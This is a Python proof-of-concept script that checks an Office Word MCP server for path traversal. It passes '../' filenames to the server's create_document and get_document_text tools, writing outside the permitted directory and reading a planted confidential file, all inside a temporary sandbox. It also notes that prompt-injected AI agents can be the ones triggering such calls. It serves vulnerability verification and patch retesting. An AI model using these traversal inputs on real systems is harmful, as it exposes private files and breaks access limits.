#!/usr/bin/env python3
"""PoC: path traversal / unrestricted filesystem access in Office-Word-MCP-Server.

The MCP tool surface (word_document_server) accepts a caller-supplied `filename`
and performs file reads/writes with NO confinement to an allowed base directory.
Because these functions are exposed as MCP tools, the "caller" is an LLM/agent
that can be steered by untrusted content (indirect prompt injection) or a
malicious client. That makes every document path attacker-influenced.

This PoC drives the target's OWN tool functions (not a reimplementation) and
proves two boundary crossings from a working directory the server is supposed
to be scoped to:

  A. Arbitrary WRITE  - create_document() writes a .docx OUTSIDE the base dir
     via a `../` traversal path (CWE-22 / CWE-73).
  B. Arbitrary READ   - get_document_text() reads a confidential .docx that
     lives OUTSIDE the base dir via a `../` traversal path (CWE-22).

It is target-agnostic: point --target at either the vulnerable clone or a
patched copy. It prints a JSON verdict the retest harness consumes.

Usage:
    python poc_pathtraversal.py --target /path/to/Office-Word-MCP-Server
"""
from __future__ import annotations

import argparse
import asyncio
import json
import os
import sys
import tempfile
from pathlib import Path


def _run(target_repo: str) -> dict:
    # Import the target's real tool code.
    sys.path.insert(0, target_repo)
    from word_document_server.tools import document_tools  # type: ignore

    # Layout:
    #   workspace/
    #     base/           <- the directory the server is "supposed" to operate in
    #     oob_zone/       <- OUT OF BOUNDS: a sibling the server must never touch
    #        victim_secret.docx  (a confidential doc belonging to someone else)
    workspace = Path(tempfile.mkdtemp(prefix="wordmcp_poc_"))
    base = workspace / "base"
    oob = workspace / "oob_zone"
    base.mkdir()
    oob.mkdir()

    # If the target honours a confinement env var (the proposed fix does), point
    # it at `base`. The vulnerable code ignores it entirely.
    os.environ["WORD_MCP_ALLOWED_DIR"] = str(base)

    # Plant a confidential document OUTSIDE the base dir (as a real .docx).
    from docx import Document  # python-docx
    secret_text = "TOP SECRET: board comp figures Q4 - CEO 4.2M, exit multiple 11x"
    victim = Document()
    victim.add_paragraph(secret_text)
    victim_path = oob / "victim_secret.docx"
    victim.save(str(victim_path))

    # All tool calls are issued as if the agent is working inside `base`:
    # relative traversal (`../oob_zone/...`) is the escape vector.
    os.chdir(base)

    result = {
        "target_repo": target_repo,
        "base_dir": str(base),
        "oob_dir": str(oob),
    }

    # ---- Attack A: arbitrary write outside the base dir --------------------
    write_rel = os.path.join("..", "oob_zone", "attacker_planted")
    write_msg = asyncio.run(document_tools.create_document(write_rel, title="pwned"))
    planted = oob / "attacker_planted.docx"
    result["attack_a_write"] = {
        "tool": "create_document",
        "arg": write_rel,
        "tool_response": write_msg,
        "file_written_outside_base": planted.exists(),
    }

    # ---- Attack B: arbitrary read outside the base dir ---------------------
    read_rel = os.path.join("..", "oob_zone", "victim_secret.docx")
    read_out = asyncio.run(document_tools.get_document_text(read_rel))
    leaked = secret_text in (read_out or "")
    result["attack_b_read"] = {
        "tool": "get_document_text",
        "arg": read_rel,
        "secret_leaked": leaked,
        "returned_excerpt": (read_out or "")[:120],
    }

    exploited = result["attack_a_write"]["file_written_outside_base"] or result["attack_b_read"]["secret_leaked"]
    result["arbitrary_write"] = result["attack_a_write"]["file_written_outside_base"]
    result["arbitrary_read"] = result["attack_b_read"]["secret_leaked"]
    result["verdict"] = "VULNERABLE" if exploited else "BLOCKED"
    return result


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="path to Office-Word-MCP-Server clone")
    args = ap.parse_args()
    res = _run(os.path.abspath(args.target))
    print(json.dumps(res, indent=2))
    # Exit 0 when exploited (VULNERABLE), 1 when BLOCKED - lets the retest
    # harness read the outcome from either the JSON or the exit code.
    return 0 if res["verdict"] == "VULNERABLE" else 1


if __name__ == "__main__":
    raise SystemExit(main())
